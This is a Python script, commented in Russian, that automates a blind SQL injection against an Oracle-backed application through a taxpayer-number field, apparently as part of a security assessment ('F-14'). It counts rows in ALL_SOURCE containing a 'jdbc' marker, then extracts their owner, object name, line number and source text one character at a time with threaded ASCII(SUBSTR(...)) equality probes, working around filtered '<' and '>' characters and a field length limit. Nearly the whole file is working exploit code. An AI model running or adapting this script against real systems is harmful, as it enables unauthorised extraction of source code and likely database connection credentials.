"""Поиск строк исходника с маркером JDBC и чтение их текста (F-14, пункт 1).

Канал прежний — слепой: условие подставляется в значение поля УНП, различие
ответов даёт один бит.

Адресация строки. Номер LINE сам по себе строку не определяет: строки с
одинаковым номером есть в десятках объектов, и скалярный подзапрос без
ROWNUM отдаёт произвольную из них (так был прочитан заголовок пакета
STANDARD вместо строки с маркером). Поэтому адрес всегда содержит сам
маркер: INSTR(TEXT,'jdbc')!=0 плюс ROWNUM=1/2 — так адресуются ровно те две
строки, которые содержат маркер.

Форма пробы. Диапазонная (BETWEEN) короче по числу запросов, но не помещается
в лимит поля вместе с адресом: приложение вырезает «>» и «<» из условия,
поэтому направление задаёт только BETWEEN. Остаётся форма равенства —
неверный кандидат стоит одного дешёвого запроса, верный — одного дорогого.
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import person_all as pa          # noqa: E402
import pass_pipeline as pp       # noqa: E402

WORKERS = 10
COMMON = [32, 9, 10, 13]
LETTERS = list(range(65, 91)) + list(range(97, 123))
DIGITS = list(range(48, 58))
PUNCT = [c for c in range(33, 127) if c not in COMMON + LETTERS + DIGITS]
CODE_ORDER = COMMON + LETTERS + DIGITS + PUNCT
DIGITS_FIRST = DIGITS


def log(msg):
    print(msg, flush=True)


def probe(cond, mode='or'):
    """Проба условия; длинные полезные нагрузки отбрасываются заранее."""
    if pp.OVERHEAD[mode] + len(cond.encode('utf-8')) > pa.MAX_PAYLOAD:
        log('  проба не помещается: %s' % cond[:70])
        return None
    try:
        return pa.oracle(cond, mode=mode)
    except Exception as exc:  # noqa: BLE001
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:80]))
        return None


def read_expr(expr, maxlen, order):
    """Текст выражения посимвольно формой равенства. Возвращает строку и карту."""
    chars = {}

    def read_position(pos):
        base = 'ASCII(SUBSTR(%s,%d))=' % (expr, pos)
        for code in order:
            if probe(base + str(code)):
                return pos, code
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for pos, code in pool.map(read_position, range(1, maxlen + 1)):
            if code is not None:
                chars[pos] = code
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    return text, chars


def read_number(expr, maxlen=8):
    """Числовое значение выражения: цифры читаются первыми кандидатами."""
    text, _chars = read_expr(expr, maxlen, DIGITS_FIRST)
    log('  значение %r → %s' % (expr[:64], text))
    try:
        return int(text)
    except ValueError:
        return None


def addr(field, rownum, marker):
    """Адрес поля строки, содержащей маркер (однозначный: маркер + ROWNUM)."""
    return ("(SELECT %s FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0 AND ROWNUM=%d)"
            % (field, marker, rownum))


def main():
    pp.patch_timeout()

    marker = sys.argv[1] if len(sys.argv) > 1 else 'jdbc'
    maxlen = int(sys.argv[2]) if len(sys.argv) > 2 else 100
    tag = marker.lower().replace('_', '')

    count_expr = "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0)" % marker
    count = read_number(count_expr, 8)
    log('строк с маркером %s: %s' % (marker, count))
    if not count:
        log('маркер не найден — нечего читать')
        return

    rows = []
    for rownum in range(1, count + 1):
        log('строка ROWNUM=%d' % rownum)
        line_no = read_number(addr('LINE', rownum, marker), 6)
        name, _c = read_expr(addr('NAME', rownum, marker), 30, CODE_ORDER)
        owner, _c = read_expr(addr('OWNER', rownum, marker), 30, CODE_ORDER)
        log('  %s.%s, строка %s' % (owner, name, line_no))
        text, chars = read_expr(addr('TEXT', rownum, marker), maxlen, CODE_ORDER)
        log('  текст (%d символов): %r' % (len(chars), text))
        rows.append({'rownum': rownum, 'line': line_no, 'name': name,
                     'owner': owner, 'text': text, 'length': len(chars)})

    state = {'marker': marker, 'count': count, 'lines': rows}
    path = os.path.join(pa.ROOT, 'data', 'grp', 'lines_%s.json' % tag)
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    log('записано: %s' % path)


if __name__ == '__main__':
    main()
